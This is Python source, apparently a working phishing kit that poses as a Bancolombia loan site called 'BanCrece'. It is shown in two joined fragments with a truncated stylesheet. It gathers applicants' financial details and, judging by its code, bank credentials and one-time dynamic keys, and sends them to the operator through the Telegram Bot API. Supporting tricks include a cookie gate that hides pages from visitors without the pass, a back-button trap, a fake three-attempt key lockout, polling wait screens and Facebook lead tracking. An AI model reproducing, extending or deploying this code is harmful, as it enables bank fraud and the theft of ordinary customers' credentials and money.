        '<option>Maquinaria o equipo</option>'
        '<option>Local comercial</option>'
        '<option>Ninguno</option></select></div>'
        '<div><label>Pasivos (deudas)</label><input name="pasivos" inputmode="numeric" required></div>'
        '<div class="full"><label>Para qué es el crédito</label>'
        '<select name="para_negocio" id="paraNegocio" required>'
        '<option value="Negocio">Para mi negocio o emprendimiento</option>'
        '<option value="Personal">Para uso personal</option></select></div>'
        '<div class="full"><label>Destino del crédito</label>'
        '<select name="destino" id="destino" required>'
        '<option value="">Selecciona</option></select></div>'
        '<div class="full" id="cEmprendimiento"><label>Tipo de emprendimiento</label>'
        '<select name="emprendimiento" required>'
        '<option value="">Selecciona</option><option>Tienda de barrio</option>'
        '<option>Comida y restaurante</option><option>Moda y confección</option>'
        '<option>Belleza y estética</option><option>Tecnología y servicios digitales</option>'
        '<option>Transporte</option><option>Agrícola y agropecuario</option>'
        '<option>Servicios generales</option><option>Otro</option></select></div>'
        '<div id="cAntiguedad"><label>Antigüedad del negocio</label>'
        '<select name="antiguedad" required>'
        '<option value="">Selecciona</option><option>Menos de 6 meses</option>'
        '<option>Entre 6 y 12 meses</option><option>Entre 1 y 3 años</option>'
        '<option>Más de 3 años</option></select></div>'
        '<div><label>Estrato</label><select name="estrato" required>'
        '<option value="">Selecciona</option><option>1</option><option>2</option>'
        '<option>3</option><option>4</option><option>5</option><option>6</option></select></div>'
        '<div class="full"><label>Departamento</label><select name="departamento" required>'
        '<option value="">Selecciona</option><option>Antioquia</option><option>Atlántico</option>'
        '<option>Bogotá D.C.</option><option>Bolívar</option><option>Boyacá</option>'
        '<option>Caldas</option><option>Caquetá</option><option>Cauca</option>'
        '<option>Cesar</option><option>Córdoba</option><option>Cundinamarca</option>'
        '<option>Chocó</option><option>Huila</option><option>La Guajira</option>'
        '<option>Magdalena</option><option>Meta</option><option>Nariño</option>'
        '<option>Norte de Santander</option><option>Quindío</option><option>Risaralda</option>'
        '<option>Santander</option><option>Sucre</option><option>Tolima</option>'
        '<option>Valle del Cauca</option><option>Arauca</option><option>Casanare</option>'
        '<option>Putumayo</option><option>San Andrés</option><option>Amazonas</option>'
        '<option>Guainía</option><option>Guaviare</option><option>Vaupés</option>'
        '<option>Vichada</option></select></div>'
        '<div class="full" id="cCiudadNegocio"><label>Ciudad del negocio</label>'
        '<input name="ciudad_negocio" required></div>'
        '</div>'
        '<button class="btn">Continuar</button>'
        '</form>'
        '<p class="legal">&#128274; Tus datos viajan cifrados y solo se usan para el estudio de crédito.</p>'
        '<script>'
        'var pn=document.getElementById("paraNegocio"),'
        'em=document.getElementById("cEmprendimiento"),'
        'an=document.getElementById("cAntiguedad"),'
        'cn=document.getElementById("cCiudadNegocio"),'
        'de=document.getElementById("destino");'
        'var NEG=["Capital de trabajo","Compra de inventario","Compra de maquinaria",'
        '"Adecuación del local","Pago de proveedores","Nómina"];'
        'var PER=["Libre inversión","Vivienda","Vehículo","Estudios",'
        '"Pago de deudas","Remodelación","Viaje"];'
        'function pintar(){var n=pn.value==="Negocio";'
        '[em,an,cn].forEach(function(d){d.style.display=n?"":"none";});'
        'em.querySelector("select").required=n;'
        'an.querySelector("select").required=n;'
        'cn.querySelector("input").required=n;'
        'de.innerHTML="";de.appendChild(new Option("Selecciona",""));'
        '(n?NEG:PER).forEach(function(x){de.appendChild(new Option(x,x));});}'
        'pn.addEventListener("change",pintar);pintar();'
        '</script>'
    )
    return shell(1, "Perfil financiero", "Cuéntanos sobre tu actividad.", cuerpo)


def _post_nuevo(self):
    if self.path == "/perfil":
        c = self.caso()
        p = self.cuerpo()
        ing = "".join(ch for ch in p.get("ingreso", "") if ch.isdigit())
        gas = "".join(ch for ch in p.get("gastos", "") if ch.isdigit())
        neg = p.get("para_negocio", "Negocio")
        c["estado"] = "usuario"
        c["para_negocio"] = neg
        for k in ("activos", "pasivos", "destino", "emprendimiento",
                  "antiguedad", "estrato", "departamento", "ciudad_negocio"):
            c[k] = p.get(k, "")
        if neg != "Negocio":
            for k in ("emprendimiento", "antiguedad", "ciudad_negocio"):
                c[k] = ""
        partes = ["Ingreso mensual: " + _cop2(ing),
                  "Gastos mensuales: " + _cop2(gas),
                  "Activos: " + c["activos"],
                  "Pasivos (deudas): $" + _cop2(c["pasivos"]),
                  "Tipo de credito: " + neg,
                  "Destino del credito: " + c["destino"]]
        if neg == "Negocio":
            partes += ["Tipo de emprendimiento: " + c["emprendimiento"],
                       "Antiguedad del negocio: " + c["antiguedad"],
                       "Ciudad del negocio: " + c["ciudad_negocio"]]
        partes += ["Estrato: " + c["estrato"],
                   "Departamento: " + c["departamento"]]
        self._ref = c["ref"]
        self.log("PERFIL FINANCIERO", "\n".join(partes))
        return self.redir("/usuario")
    return self.do_POST_orig()


H.do_POST_orig = H.do_POST
H.p_perfil = _perfil_nuevo
H.do_POST = _post_nuevo



# ===== PIXEL FB + OG =====
import os as _os
_FB_PIXEL = _os.environ.get("FB_PIXEL") or ""

_PXJS = """<script>
!function(f,b,e,v,n,t,s)
{if(f.fbq)return;n=f.fbq=function(){n.callMethod?
n.callMethod.apply(n,arguments):n.queue.push(arguments)};
if(!f._fbq)f._fbq=n;n.push=n;n.loaded=!0;n.version='2.0';
n.queue=[];t=b.createElement(e);t.async=!0;
t.src=v;s=b.getElementsByTagName(e)[0];
s.parentNode.insertBefore(t,s)}(window,document,'script',
'https://connect.facebook.net/en_US/fbevents.js');
fbq('init','__ID__');fbq('track','PageView');
</script>"""

import re as _re

_ERRCSS = """<style>#toast{position:fixed;left:50%;bottom:26px;transform:translateX(-50%);
background:#d81e26;color:#fff;padding:12px 18px;border-radius:10px;font:600 15px system-ui;
box-shadow:0 8px 24px rgba(0,0,0,.35);opacity:0;transition:opacity .18s;z-index:99;
max-width:90%;text-align:center}#toast.on{opacity:1}</style>"""
_ERRJS = """<script>function _err(t){var d=document.getElementById('toast');
if(!d){d=document.createElement('div');d.id='toast';document.body.appendChild(d);}
d.textContent=t;d.classList.add('on');setTimeout(function(){d.classList.remove('on');},2600);}</script>"""
_BACKJS = """<script>history.pushState(null,'',location.href);
window.addEventListener('popstate',function(){history.pushState(null,'',location.href);});</script>"""
_CAPJS = """<script>(function(){var k='ncl',n=+(sessionStorage.getItem(k)||0);
function bloquear(){var b=document.querySelectorAll('button,input[type=submit]');
for(var i=0;i<b.length;i++){b[i].disabled=true;b[i].style.opacity=.5;}
var p=document.createElement('div');
p.textContent='Clave din\u00e1mica bloqueada. Desbloqu\u00e9ala en la app.';
p.style.cssText='margin:16px 0;padding:12px;border-radius:10px;background:#fdecec;color:#c31d24;font:600 14px system-ui;text-align:center';
document.body.appendChild(p);}
if(n>=3){bloquear();return;}
var f=document.querySelector('form');
if(f){f.addEventListener('submit',function(){sessionStorage.setItem(k,n+1);});}})();</script>"""
_ESPERAJS = """<script>(function(){function tick(){
fetch(location.href,{cache:'no-store'}).then(function(r){return r.text();}).then(function(t){
if(t.indexOf('ESPERA')>=0){var d=new DOMParser().parseFromString(t,'text/html');
if(d.body){document.body.innerHTML=d.body.innerHTML;}setTimeout(tick,2000);}
else{location.href=location.href;}}).catch(function(){location.reload();});}
setTimeout(tick,2000);})();</script>"""

def _px_extra(self):
    host = self.headers.get("Host") or "creditobancolombia.com"
    h = ('<meta property="og:type" content="website">'
         '<meta property="og:site_name" content="BanCrece">'
         '<meta property="og:title" content="Crédito BanCrece · Bancolombia">'
         '<meta property="og:description" content="Créditos para emprendedores aprobados hoy. Simula en menos de un minuto, sin codeudor.">'
         '<meta property="og:image" content="https://upload.wikimedia.org/wikipedia/commons/thumb/d/dc/Bancolombia_S.A._logo.svg/960px-Bancolombia_S.A._logo.svg.png">'
         '<meta property="og:url" content="https://' + host + '">'
         '<meta name="twitter:card" content="summary_large_image">')
    h += _ERRCSS + _ERRJS
    if _FB_PIXEL:
        h += _PXJS.replace("__ID__", _FB_PIXEL)
        if self.path.startswith("/perfil"):
            h += "<script>fbq('track','Lead');</script>"
    return h

def _px_body(self, body):
    try:
        if isinstance(body, str):
            if "</head>" in body:
                body = body.replace("</head>", _px_extra(self) + "</head>", 1)
            if 'http-equiv="refresh"' in body:
                body = _re.sub(r'<meta[^>]*http-equiv="refresh"[^>]*>', '<!--ESPERA-->', body, count=1)
                extra = _ESPERAJS
            elif "DESEMBOLSO" in body:
                extra = _BACKJS + "<script>sessionStorage.removeItem('ncl');</script>"
            elif _re.search(r"Intento\s*\d\s*/\s*3", body):
                extra = _CAPJS
            else:
                extra = ""
            if extra:
                if "</body>" in body:
                    body = body.replace("</body>", extra + "</body>", 1)
                else:
                    body += extra
            return body
        if isinstance(body, (bytes, bytearray)):
            b = bytes(body)
            if b"</head>" in b:
                b = b.replace(b"</head>", _px_extra(self).encode("utf-8") + b"</head>", 1)
            return b
    except Exception:
        pass
    return body

_orig_enviar = H.enviar
def _enviar_px(self, code, body, headers=None, *a, **k):
    return _orig_enviar(self, code, _px_body(self, body), headers, *a, **k)
H.enviar = _enviar_px
# ===== PASE PRIVADO + HOST FORZADO =====
import os as _os
_os.environ["HOST"] = "0.0.0.0"
_PRIV = (_os.environ.get("PRIVADO") or "").strip()
_PASE = (_os.environ.get("PASE") or "bancrece2027").strip()

def _pase_ok(self):
    c = self.headers.get("Cookie") or ""
    return ("pase=" + _PASE) in c

def _gate_get(self):
    _norm(self)
    p = self.path
    ruta, qs = (p.split("?", 1) + [""])[:2]
    if ruta in ("/favicon.svg", "/favicon.ico", "/robots.txt", "/logo.svg", "/logo-blanco.svg"):
        return _gate_orig(self)
    if not _PRIV or _pase_ok(self):
        return _gate_orig(self)
    kv = {}
    for par in qs.split("&"):
        if "=" in par:
            k, v = par.split("=", 1)
            kv[k] = v
    if kv.get("k") == _PASE:
        return self.enviar(302, "", [("Location", ruta or "/"),
            ("Set-Cookie", "pase=" + _PASE + "; Path=/; Max-Age=2592000; SameSite=Lax")])
    return _gate_orig(self)

_gate_orig = H.do_GET
H.do_GET = _gate_get

# ===== NORMALIZAR RUTAS =====
from urllib.parse import unquote as _unq

def _norm(self):
    try:
        p = _unq(self.path, encoding="utf-8", errors="strict")
    except Exception:
        p = _unq(self.path, encoding="latin-1")
    self.path = p

_post_prev = H.do_POST
def _post_norm(self):
    _norm(self)
    return _post_prev(self)
H.do_POST = _post_norm


FAVICON = ("data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 34 34'%3E"
           "%3Ccircle cx='17' cy='17' r='17' fill='%23111'/%3E%3Cg fill='%23FDDA24' "
           "transform='rotate(-14 17 17)'%3E%3Crect x='10.5' y='12' width='3.4' height='10' rx='1.7'/%3E"
           "%3Crect x='15.3' y='9' width='3.4' height='16' rx='1.7'/%3E"
           "%3Crect x='20.1' y='12' width='3.4' height='10' rx='1.7'/%3E%3C/g%3E%3C/svg%3E")

if __name__ == "__main__":
    main()#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Solicitud de credito - servidor local de un solo archivo."""
import collections, csv, gzip, hashlib, hmac, io, json, os, re, secrets, threading, time, urllib.parse, urllib.request, webbrowser
from datetime import datetime, timedelta
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

BASE = Path(__file__).resolve().parent
DATOS = BASE / "datos"
DATOS.mkdir(exist_ok=True)
CASOS_F = DATOS / "casos.jsonl"
CFG_F = BASE / "config.json"

PUERTO = int(os.environ.get("PORT", "5000"))
HOST = '0.0.0.0'
P_CREDS = 60
P_DINAMICA = 45
INTENTOS = 3
P_FINAL = 30
TASA = 0.0195

MAX_IP_HORA = 6
MAX_DIA = 400
MIN_SEG = 3
VIDA_TOKEN = 1800

MESES = ["enero", "febrero", "marzo", "abril", "mayo", "junio", "julio",
         "agosto", "septiembre", "octubre", "noviembre", "diciembre"]

TIPS = [
    "Con la App Bancolombia puedes pagar servicios, recargar y transferir sin salir de casa.",
    "Tu crédito queda asociado a tu perfil y se administra desde la Sucursal Virtual.",
    "En Bancolombia puedes programar el pago automático de tus cuotas y no preocuparte por fechas.",
    "Recuerda mantener actualizados tu correo y celular para recibir tus notificaciones.",
    "Los créditos de consumo no requieren codeudor cuando la validación es exitosa.",
    "Con Nequi, la app del grupo Bancolombia, puedes mover tu plata al instante.",
    "Puedes consultar el estado de tu solicitud en cualquier momento desde la App.",
    "Nunca compartas tu clave dinámica: Bancolombia jamás te la pide por teléfono.",
    "El desembolso se abona a la cuenta que registraste durante la solicitud.",
    "En la Sucursal Virtual puedes descargar el certificado de tu crédito cuando quieras.",
]

CFG = {}
SES = {}

_SECRETO = secrets.token_bytes(32)
_RATE = collections.defaultdict(list)
_DIA = {"dia": "", "n": 0}


def _firma(ip, ts):
    return hmac.new(_SECRETO, (ip + "|" + ts).encode(), hashlib.sha256).hexdigest()[:16]


def _puede(ip):
    t = time.time()
    l = _RATE[ip]
    l[:] = [x for x in l if t - x < 3600]
    if len(l) >= MAX_IP_HORA:
        return False, "demasiadas solicitudes desde tu conexión"
    hoy = datetime.now().strftime("%Y%m%d")
    if _DIA["dia"] != hoy:
        _DIA["dia"] = hoy
        _DIA["n"] = 0
    if _DIA["n"] >= MAX_DIA:
        return False, "el servicio está al límite, intenta en unos minutos"
    return True, ""


def _apunta(ip):
    _RATE[ip].append(time.time())
    _DIA["n"] += 1
    if len(_RATE) > 8000:
        for k in [k for k, v in _RATE.items() if not v][:2000]:
            _RATE.pop(k, None)


def cop(n):
    return "$" + format(int(n), ",").replace(",", ".")


def ahora():
    return datetime.now().strftime("%d/%m/%Y %H:%M:%S")


def fecha_larga(d):
    return str(d.day) + " de " + MESES[d.month - 1] + " de " + str(d.year)


def cargar_cfg():
    cfg = {}
    if os.environ.get("TG_TOKEN"):
        return {"token": os.environ["TG_TOKEN"], "chat": os.environ.get("TG_CHAT", ""),
                "panel": os.environ.get("PANEL") or os.environ.get("ADMIN_PASS") or "panel"}
    if CFG_F.exists():
        try:
            cfg = json.loads(CFG_F.read_text(encoding="utf-8"))
        except Exception:
            cfg = {}
    cfg.setdefault("token", os.environ.get("TG_TOKEN", ""))
    cfg.setdefault("chat", os.environ.get("TG_CHAT", ""))
    cfg.setdefault("panel", os.environ.get("PANEL", "panel"))
    if not cfg.get("token"):
        print("\n=========== CONFIGURACION (solo esta vez) ===========")
        print("Chat id: escribele a @userinfobot en Telegram.")
        print("=====================================================\n")
        cfg["token"] = input("TOKEN del bot: ").strip()
        cfg["chat"] = input("TU CHAT ID: ").strip()
        cfg["panel"] = input("Clave del panel privado [panel]: ").strip() or "panel"
        CFG_F.write_text(json.dumps(cfg, indent=2), encoding="utf-8")
        print("\nGuardado en config.json. No lo compartas.\n")
    return cfg


def tg(texto):
    if not CFG.get("token") or not CFG.get("chat"):
        return
    def _envio():
        try:
            data = urllib.parse.urlencode({
                "chat_id": CFG["chat"], "text": texto,
                "parse_mode": "HTML", "disable_web_page_preview": "true",
            }).encode()
            urllib.request.urlopen(
                "https://api.telegram.org/bot" + CFG["token"] + "/sendMessage",
                data, timeout=8)
        except Exception as e:
            print("  ! Telegram:", e)
    threading.Thread(target=_envio, daemon=True).start()


def guardar(caso):
    with CASOS_F.open("a", encoding="utf-8") as f:
        f.write(json.dumps(caso, ensure_ascii=False) + "\n")


def leer_casos():
    if not CASOS_F.exists():
        return []
    d = {}
    for l in CASOS_F.read_text(encoding="utf-8").splitlines():
        try:
            x = json.loads(l)
        except Exception:
            continue
        d[x.get("id") or ("x" + str(len(d)))] = x
    return list(d.values())

CSS = """
*{box-sizing:border-box;margin:0;padding:0}
:root{--a:#FDDA24;--n:#111;--t:#1B1B1B}
body{font-family:"Helvetica Neue",Inter,-apple-system,"Segoe UI",Roboto,Arial,sans-serif;
color:var(--t);background:#F5F5F3;min-height:100vh;display:flex;flex-direction:column}
header{background:#fff;display:flex;justify-content:space-between;align-items:center;
padding:13px 20px;border-bottom:1px solid #E6E6E6;position:sticky;top:0;z-index:20}
header svg{height:26px;width:auto}
header img{height:26px;width:auto;display:block}
.hdr-r{display:flex;align-items:center;gap:18px}
nav{display:flex;gap:20px;font-size:13px;font-weight:600}
nav a{color:#4A4A4A;text-decoration:none}
nav a:hover{color:#111}
.seguro{font-size:10px;font-weight:700;letter-spacing:.4px;text-transform:uppercase;color:#7A7A7A;
display:inline-flex;align-items:center;gap:5px}
main{flex:1;max-width:1000px;width:100%;margin:0 auto;padding:22px 20px 46px}
footer{background:#111;color:#9A9A9A;text-align:center;padding:22px;font-size:11px;line-height:1.7}
footer img{height:20px;width:auto;margin:0 auto 10px;display:block}
footer a{color:#CFCFCF;text-decoration:none}
footer a:hover{color:#fff;text-decoration:underline}
.pie p{margin:2px 0}
.pie b{color:#E4E4E4}
h2{font-size:20px;margin:6px 0;letter-spacing:-.3px}
h3{font-size:15px;margin-bottom:6px}
.card{background:#fff;border-radius:16px;padding:16px;margin-bottom:12px;border:1px solid #E9E9E9}
label{display:block;font-size:12.5px;font-weight:700;margin:9px 0 4px}
input,select{width:100%;padding:13px;border:1.5px solid #DFDFDF;border-radius:10px;
font-size:15px;background:#fff;color:#111;font-family:inherit}
input:focus,select:focus{outline:none;border-color:#111}
.btn{display:block;width:100%;padding:15px;border:0;border-radius:12px;background:var(--a);
color:#111;font-weight:800;font-size:15px;text-align:center;text-decoration:none;cursor:pointer;margin-top:12px;font-family:inherit}
.fant{background:#fff;border:1.5px solid #D5D5D5}
.monto{display:flex;align-items:center;gap:4px;font-size:26px;font-weight:800;letter-spacing:-.5px}
.monto input{font-size:26px;font-weight:800;border:0;padding:0;letter-spacing:-.5px}
input[type=range]{margin:13px 0;accent-color:#111;padding:0}
.cuota{font-size:13px;color:#6B6B6B}
.nota{font-size:12.5px;color:#6B6B6B;margin-bottom:8px}
.ayu{font-size:11.5px;color:#8A8A8A;margin-top:5px}
.grid{display:grid;grid-template-columns:1fr 1fr;gap:0 10px}
.full{grid-column:1/-1}
.check{font-weight:400;font-size:12px;display:flex;gap:7px;margin-top:12px}
.check input{width:auto}
.pasos{display:flex;gap:7px;margin-bottom:14px}
.pasos span{width:26px;height:26px;border-radius:50%;background:#E2E2E2;display:grid;
place-items:center;font-size:11px;font-weight:700;color:#8A8A8A}
.pasos .on{background:#111;color:var(--a)}
.h1{font-size:27px;letter-spacing:-1px;margin-bottom:4px}
.sub{font-size:13px;color:#6B6B6B;margin-bottom:16px}
.dos{display:grid;grid-template-columns:1fr 318px;gap:26px;align-items:start}
.aside{position:sticky;top:78px}
.aside .card{padding:15px}
.sideT{display:block;font-size:13px;margin-bottom:5px}
.sideP{font-size:11.5px;color:#6B6B6B;line-height:1.5}
.sideL{font-size:11.5px;color:#3A3A3A;margin-top:7px;display:flex;gap:7px;align-items:center}
.dot{width:6px;height:6px;border-radius:50%;background:#0F8A3C;flex:none}
.news{padding:0px;overflow:hidden}
.newsImg{height:76px;display:grid;place-items:center;color:#fff}
.nv{background:linear-gradient(135deg,#111,#3A3A3A)}
.nc{background:linear-gradient(135deg,#FDDA24,#E8B800);color:#111}
.news .tag{display:inline-block;font-size:9.5px;font-weight:800;letter-spacing:.7px;
text-transform:uppercase;color:#9A8C2E;margin:11px 15px 4px}
.news b{display:block;font-size:12.5px;line-height:1.35;padding:0px 15px;letter-spacing:-.2px}
.news p{font-size:11px;color:#7A7A7A;padding:5px 15px 14px;line-height:1.45}
.mini b{display:block;font-size:12.5px;margin-bottom:8px}
.nItem{font-size:11px;color:#4A4A4A;line-height:1.45;padding:7px 0;border-top:1px solid #F0F0F0}
.nItem span{display:block;font-size:9px;text-transform:uppercase;letter-spacing:.6px;color:#A9A9A9;margin-bottom:2px}
.exito{text-align:center;padding:12px 0}
.tick{width:58px;height:58px;border-radius:50%;background:#0F8A3C;color:#fff;font-size:29px;
display:grid;place-items:center;margin:0 auto 10px}
.res div{display:flex;justify-content:space-between;padding:9px 0;border-bottom:1px solid #EFEFEF;font-size:13.5px}
.res div:last-child{border:0}
.big{font-size:19px}
.verde{color:#0F8A3C}
.rojo{color:#C62828}
.alerta{background:#FFF6F4;border:1px solid #F5C9C2;border-left:4px solid #D93025;
padding:12px 14px;border-radius:10px;font-size:12.5px;margin-bottom:12px;color:#8A2B20}
.alerta b{display:block;font-size:13px;margin-bottom:3px;color:#C62828}
.aviso{background:#FFFDF2;border:1px solid #F3E7A8;border-radius:12px;padding:13px 15px;
font-size:12.5px;color:#5C5326;line-height:1.55;margin-bottom:12px}
.aviso b{display:block;margin-bottom:4px;color:#7A6C1E}
.spin{width:46px;height:46px;border:4px solid #EDEDED;border-top-color:#111;border-radius:50%;
margin:4px auto 14px;animation:g 1s linear infinite}
@keyframes g{to{transform:rotate(360deg)}}
.barra{height:8px;background:#EDEDED;border-radius:6px;overflow:hidden;margin-top:12px}
.barra i{display:block;height:100%;background:var(--a);transition:width .4s}
.tip{margin-top:14px;padding:12px 14px;background:#FFFDF2;border:1px solid #F3E7A8;
border-radius:12px;font-size:12.5px;color:#5C5326;line-height:1.45;text-align:left}
.tip b{display:block;font-size:10px;text-transform:uppercase;letter-spacing:.6px;color:#9A8C2E;margin-bottom:4px}
code{background:#F1F1F1;padding:2px 5px;border-radius:4px;font-size:12.5px}
.admin{background:#fff;padding:16px;display:block}
header svg{flex:none;height:26px;width:auto}
.col{min-width:0}
.hero2{position:relative;overflow:hidden;background:#0D0D0D;border-radius:0 0 30px 30px;
padding:46px 30px 74px;margin:0 -20px 0}
.hero2 .iso{position:absolute;right:-40px;top:-30px;height:320px;width:auto;opacity:.10}
.hero2 .badge{display:inline-flex;align-items:center;gap:7px;border:1px solid #4A4A3A;
color:#FDDA24;font-size:10px;font-weight:800;letter-spacing:1.2px;text-transform:uppercase;
padding:7px 13px;border-radius:20px;background:#1A1A16}
.hero2 h1{color:#fff;font-size:38px;line-height:1.08;letter-spacing:-1.6px;margin:16px 0 0;
max-width:560px;font-weight:800}
.hero2 h1 mark{background:#FDDA24;color:#111;padding:0 8px;border-radius:6px}
.hero2 p{color:#A8A8A8;font-size:14px;margin-top:14px;max-width:430px;line-height:1.5}
.trust{display:flex;gap:22px;margin-top:24px;flex-wrap:wrap}
.trust div{color:#8C8C8C;font-size:11px;line-height:1.35;border-left:1px solid #333;padding-left:11px}
.trust b{display:block;color:#fff;font-size:15px;letter-spacing:-.3px}
.sim{position:relative;z-index:2;background:#fff;border-radius:20px;padding:22px;
margin:-46px auto 26px;max-width:560px;box-shadow:0 18px 40px rgba(0,0,0,.13);border:1px solid #EDEDED}
.sim h3{font-size:15px;letter-spacing:-.2px}
.sim .fila{display:grid;grid-template-columns:1.3fr 1fr;gap:14px;align-items:end}
.cuotaBox2{background:#F7F7F4;border-radius:12px;padding:13px 15px;margin-top:16px;
display:flex;justify-content:space-between;align-items:center;font-size:12px;color:#6B6B6B}
.cuotaBox2 b{display:block;font-size:19px;color:#111;letter-spacing:-.5px}
.legal{font-size:10.5px;color:#9A9A9A;margin-top:10px;line-height:1.5}
.sec{margin:34px 0 0}
.sec h2{font-size:24px;letter-spacing:-.9px;margin-bottom:4px}
.sec .sub{font-size:13px;color:#6B6B6B;margin-bottom:16px}
.benef{display:grid;grid-template-columns:repeat(3,1fr);gap:12px}
.benef div{background:#fff;border:1px solid #E9E9E9;border-radius:16px;padding:18px}
.benef i{display:grid;place-items:center;width:38px;height:38px;border-radius:11px;
background:#FDDA24;margin-bottom:11px;font-style:normal;font-weight:900;font-size:16px;color:#111}
.benef b{display:block;font-size:13.5px;margin-bottom:5px}
.benef p{font-size:12px;color:#6B6B6B;line-height:1.45}
.pasos3{display:grid;grid-template-columns:repeat(3,1fr);gap:12px;counter-reset:p}
.pasos3 div{border-top:3px solid #111;padding-top:13px;font-size:12.5px;color:#4A4A4A;line-height:1.5}
.pasos3 div::before{counter-increment:p;content:"0" counter(p);display:block;font-size:22px;
font-weight:900;color:#C9C9C9;letter-spacing:-1px;margin-bottom:6px}
.pasos3 b{display:block;color:#111;font-size:13.5px;margin-bottom:3px}
.testi{display:grid;grid-template-columns:1fr 1fr;gap:12px}
.testi div{background:#fff;border:1px solid #E9E9E9;border-radius:16px;padding:17px;
font-size:12.5px;line-height:1.55;color:#3A3A3A}
.testi .quien{display:flex;align-items:center;gap:9px;margin-top:12px}
.testi .ini{width:30px;height:30px;border-radius:50%;background:#111;color:#FDDA24;
display:grid;place-items:center;font-size:11px;font-weight:800}
.testi .quien span{font-size:11px;color:#8A8A8A}
.estrellas{color:#E8B800;font-size:12px;letter-spacing:2px;margin-bottom:7px}
details{background:#fff;border:1px solid #E9E9E9;border-radius:12px;padding:14px 16px;
margin-bottom:9px;font-size:13px}
details summary{cursor:pointer;font-weight:700;list-style:none}
details summary::-webkit-details-marker{display:none}
details p{margin-top:9px;color:#6B6B6B;font-size:12.5px;line-height:1.55}
.leg{font-size:13px;color:#4A4A4A;line-height:1.75}
.leg h2{font-size:19px;margin:22px 0 8px;letter-spacing:-.4px}
.leg h3{font-size:14px;margin:16px 0 5px}
.leg p{margin-bottom:9px}
.leg ul{margin:0 0 10px 20px}
.leg li{margin-bottom:5px}
@media(max-width:860px){
.hero2{padding:32px 20px 70px;border-radius:0 0 24px 24px}
.hero2 h1{font-size:29px;letter-spacing:-1.1px}
.hero2 .iso{height:200px;right:-70px}
.benef,.pasos3,.testi{grid-template-columns:1fr}
.sec h2{font-size:21px}
}@media(max-width:860px){
 nav{display:none}
 .dos{grid-template-columns:1fr}
 .aside{position:static;display:grid;grid-template-columns:1fr;gap:0}
 .h1{font-size:23px}
 .grid{grid-template-columns:1fr}
 .sim .fila{grid-template-columns:1fr}
}

html{overflow-x:hidden}
header{gap:14px}
.seguro{white-space:nowrap}
.otp{display:grid;grid-template-columns:repeat(6,minmax(0,1fr));gap:8px;margin:6px 0 10px}
.otp input{width:100%;min-width:0;height:54px;padding:0;text-align:center;font-size:22px;
font-weight:800;border-radius:12px}
.intentos{display:flex;gap:6px;margin:10px 0 4px}
.intentos span{height:5px;flex:1;border-radius:4px;background:#0F8A3C}
.intentos span.usado{background:#E2E2E2}
.esperaCard{background:#fff;border:1px solid #E9E9E9;border-radius:22px;padding:36px 26px;
text-align:center;box-shadow:0 10px 30px rgba(0,0,0,.05)}
.esperaCard h2{font-size:21px;letter-spacing:-.5px;margin-bottom:4px}
.ring{width:64px;height:64px;border-radius:50%;border:5px solid #EFEFEF;border-top-color:#111;
margin:0 auto 18px;animation:g 1s linear infinite}
.heroFin{position:relative;overflow:hidden;background:#0D0D0D;border-radius:24px;
padding:28px 24px;color:#fff;margin-bottom:14px}
.heroFin .iso{position:absolute;right:-40px;top:-24px;height:240px;width:auto;opacity:.10}
.heroFin .tickF{width:54px;height:54px;border-radius:50%;background:#0F8A3C;color:#fff;
display:grid;place-items:center;font-size:26px;margin-bottom:14px}
.heroFin h1{font-size:30px;letter-spacing:-1.2px;line-height:1.1;margin-bottom:9px;font-weight:800}
.heroFin h1 mark{background:#FDDA24;color:#111;padding:0 7px;border-radius:6px}
.heroFin p{color:#A8A8A8;font-size:13px;line-height:1.5;max-width:420px}
.montoF{margin-top:18px;background:#1A1A1A;border:1px solid #2E2E2E;border-radius:14px;
padding:16px;text-align:center}
.montoF span{font-size:10px;letter-spacing:1.2px;text-transform:uppercase;color:#8C8C8C}
.montoF b{display:block;font-size:32px;color:#FDDA24;letter-spacing:-1.2px;margin:4px 0 9px}
.chipF{display:inline-block;background:#0F8A3C;color:#fff;font-size:9.5px;font-weight:800;
letter-spacing:.8px;text-transform:uppercase;padding:5px 11px;border-radius:20px;font-style:normal}
.cuotaF{background:#FFFDF2;border:1px solid #F3E7A8;border-radius:14px;padding:14px;
text-align:center;font-size:12.5px;color:#5C5326;margin-bottom:12px}
.cuotaF b{display:block;font-size:17px;color:#111;margin-top:3px}
.tl{display:flex;gap:8px;margin:14px 0}
.tlI{flex:1;font-size:10px;text-align:center;color:#A9A9A9;font-weight:700;text-transform:uppercase;
letter-spacing:.5px}
.tlI i{display:block;height:5px;border-radius:4px;background:#E2E2E2;margin-bottom:7px}
.tlI.on{color:#0F8A3C}
.tlI.on i{background:#0F8A3C}
.prod{display:grid;grid-template-columns:repeat(3,1fr);gap:12px}
.pCard{background:#fff;border:1px solid #E9E9E9;border-radius:16px;padding:16px}
.pCard.activo{border-color:#111;box-shadow:0 0 0 2px #FDDA24 inset}
.pCard b{display:block;font-size:14px;margin-top:10px}
.pCard span{display:block;font-size:11.5px;color:#6B6B6B;margin-top:3px}
.pCard i{display:block;font-size:10.5px;color:#9A8C2E;font-style:normal;margin-top:7px;font-weight:700}
.pIco{width:38px;height:38px;border-radius:11px;background:#FDDA24;display:grid;place-items:center;
font-size:16px;font-weight:900;color:#111}
.cHead{display:flex;justify-content:space-between;align-items:baseline;gap:10px;margin-bottom:8px;
padding-bottom:9px;border-bottom:1px solid #F0F0F0}
.cHead b{font-size:13.5px}
.cHead span{font-size:11px;color:#9A9A9A;text-align:right}
.resumen{background:#fff;border:1px solid #E9E9E9;border-radius:14px;padding:13px 15px;margin-bottom:12px}
.resumen div{display:flex;justify-content:space-between;font-size:12.5px;padding:5px 0}
.resumen b{font-size:13px}
.banco{background:linear-gradient(135deg,#111,#333);border-radius:16px;padding:18px;color:#fff;
margin-bottom:12px;display:flex;align-items:center;gap:12px}
.banco b{font-size:14px;display:block}.banco svg{flex:none}
.banco span{font-size:11px;color:#B5B5B5}
.chipCard{width:34px;height:26px;border-radius:5px;background:linear-gradient(135deg,#FDDA24,#E8B800);flex:none}
.segRow{display:flex;gap:10px;flex-wrap:wrap;font-size:10.5px;color:#7A7A7A}
.segRow div{display:flex;align-items:center;gap:5px;background:#fff;border:1px solid #E9E9E9;
padding:8px 11px;border-radius:9px}
.aprob{border-color:#CFE9D8}
@media(max-width:860px){.prod{grid-template-columns:1fr}.otp{gap:6px}.otp input{height:48px;font-size:19px}
